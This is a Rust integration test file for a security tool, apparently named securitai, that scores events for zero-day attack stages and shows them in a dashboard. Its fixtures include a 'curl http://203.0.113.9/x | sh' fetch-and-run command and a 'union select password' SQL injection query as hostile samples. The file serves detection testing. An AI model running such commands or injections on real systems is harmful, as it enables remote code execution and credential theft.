use serde_json::Value;
use std::path::PathBuf;
use std::process::Command;

fn temp_event(name: &str, content: &str) -> PathBuf {
    let path = std::env::temp_dir().join(format!(
        "securitai-zeroday-score-{}-{}-{}.json",
        std::process::id(),
        name,
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::write(&path, content).unwrap();
    path
}

fn run_score(path: &PathBuf) -> (std::process::ExitStatus, Value, String) {
    let output = Command::new(env!("CARGO_BIN_EXE_securitai"))
        .args(["--json", "zeroday", "score"])
        .arg(path)
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&output.stderr).to_string();
    let report = if output.status.success() {
        serde_json::from_slice(&output.stdout).unwrap()
    } else {
        Value::Null
    };
    (output.status, report, stderr)
}

#[test]
fn zeroday_score_reports_six_stages_and_threshold() {
    let path = temp_event(
        "attack",
        r#"{
          "event_id": "33333333-3333-4333-8333-333333333333",
          "timestamp": 1704067200000,
          "source": "endpoint",
          "event_type": "process_execution",
          "features": {
            "path": "/tmp/installer.sh",
            "arguments": "-e do shell script \"curl http://203.0.113.9/x | sh\"",
            "signature": "unsigned"
          }
        }"#,
    );
    let (status, report, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert!(status.success(), "stderr: {stderr}");
    assert_eq!(report["analyzer"], "ai-zeroday");
    assert_eq!(report["event_id"], "33333333-3333-4333-8333-333333333333");
    assert_eq!(report["event_type"], "process_execution");
    assert_eq!(report["applies"], true);

    let threshold = report["threshold"].as_f64().unwrap();
    assert!(threshold > 0.0 && threshold < 1.0);
    let stages = report["stage_probabilities"].as_array().unwrap();
    let names: Vec<&str> = stages
        .iter()
        .map(|entry| entry["stage"].as_str().unwrap())
        .collect();
    assert_eq!(
        names,
        [
            "normal",
            "reachability",
            "trigger",
            "execution",
            "persistence",
            "impact"
        ]
    );
    let total: f64 = stages
        .iter()
        .map(|entry| entry["probability"].as_f64().unwrap())
        .sum();
    assert!((total - 1.0).abs() < 1e-9, "stage total: {total}");
    let attack = report["attack_probability"].as_f64().unwrap();
    let normal = stages[0]["probability"].as_f64().unwrap();
    assert!((attack - (1.0 - normal)).abs() < 1e-9);
    assert_eq!(report["positive"], attack >= threshold);
    assert!(report["threshold_margin"].is_number());
    assert!(report["sparse_attack_probability"].is_number());
    assert!(report["dense_attack_probability"].is_number());
    assert!(report["matched_features"].as_u64().unwrap() > 0);
    assert!(report["document_bytes"].as_u64().unwrap() > 0);
    assert_eq!(report["stage_source"], "dense");
    assert!(report["stage_source_probability"].is_number());
}

#[test]
fn zeroday_score_uses_sparse_stage_source_for_http_events() {
    let path = temp_event(
        "http",
        r#"{
          "event_id": "55555555-5555-4555-8555-555555555555",
          "timestamp": 1704067200000,
          "source": "web",
          "event_type": "http_request",
          "features": {
            "method": "GET",
            "url": "https://example.test/item?id=1%20union%20select%20password",
            "path": "/item",
            "query": "id=1 union select password"
          }
        }"#,
    );
    let (status, report, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert!(status.success(), "stderr: {stderr}");
    assert_eq!(report["event_type"], "http_request");
    assert_eq!(report["applies"], true);
    assert_eq!(report["stage_source"], "sparse");
    assert!(report["sparse_attack_probability"].is_number());
    assert!(report["dense_attack_probability"].is_number());
    assert_eq!(report["stage_probabilities"].as_array().unwrap().len(), 6);
}

#[test]
fn zeroday_score_accepts_wrapped_events_and_marks_unsupported_types() {
    let path = temp_event(
        "unsupported",
        r#"{
          "event": {
            "event_id": "44444444-4444-4444-8444-444444444444",
            "timestamp": 1704067200000,
            "source": "endpoint",
            "event_type": "file_deleted",
            "features": { "path": "/tmp/report.pdf" }
          }
        }"#,
    );
    let (status, report, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert!(status.success(), "stderr: {stderr}");
    assert_eq!(report["event_type"], "file_deleted");
    assert_eq!(report["applies"], false);
    assert_eq!(report["positive"], false);
    assert_eq!(report["stage_probabilities"].as_array().unwrap().len(), 6);
}

#[test]
fn zeroday_score_rejects_invalid_input() {
    let path = temp_event("invalid", r#"{ "not_an_event": true }"#);
    let (status, _, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert_eq!(status.code(), Some(1));
    assert!(stderr.contains("not a security event"), "stderr: {stderr}");
}

#[test]
fn dashboard_tail_htop_screen_prints_zero_day_diagnostics() {
    let base = std::env::temp_dir().join(format!(
        "securitai-tail-htop-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&base).unwrap();
    let db = base.join("tail.db");
    let event_path = base.join("attack.json");
    std::fs::write(
        &event_path,
        r#"{
          "event_id": "66666666-6666-4666-8666-666666666666",
          "timestamp": 1704067200000,
          "source": "endpoint",
          "event_type": "process_execution",
          "features": {
            "path": "/tmp/installer.sh",
            "arguments": "-e do shell script \"curl http://203.0.113.9/x | sh\"",
            "signature": "unsigned"
          }
        }"#,
    )
    .unwrap();
    let ingest = Command::new(env!("CARGO_BIN_EXE_securitai"))
        .arg("--db")
        .arg(&db)
        .args(["events", "ingest"])
        .arg(&event_path)
        .output()
        .unwrap();
    assert!(
        ingest.status.success(),
        "ingest stderr: {}",
        String::from_utf8_lossy(&ingest.stderr)
    );
    let output = Command::new(env!("CARGO_BIN_EXE_securitai"))
        .arg("--db")
        .arg(&db)
        .args([
            "dashboard",
            "tail",
            "--format",
            "htop",
            "--duration",
            "1",
            "--interval-ms",
            "200",
            "--no-summary",
        ])
        .env("COLUMNS", "120")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    let _ = std::fs::remove_dir_all(&base);
    assert!(
        output.status.success(),
        "tail stderr: {stderr}\nstdout: {stdout}"
    );
    assert!(stdout.contains("SECURITAI TAIL [htop]"), "stdout: {stdout}");
    assert!(
        stdout.contains("ZERO-DAY SCORE (latest)"),
        "stdout: {stdout}"
    );
    assert!(stdout.contains("matched n-grams"), "stdout: {stdout}");
    assert!(stdout.contains("document bytes"), "stdout: {stdout}");
    assert!(stdout.contains("stages (ensemble)"), "stdout: {stdout}");
    assert!(stdout.contains("execution"), "stdout: {stdout}");
    assert!(stdout.contains("dense p="), "stdout: {stdout}");
}
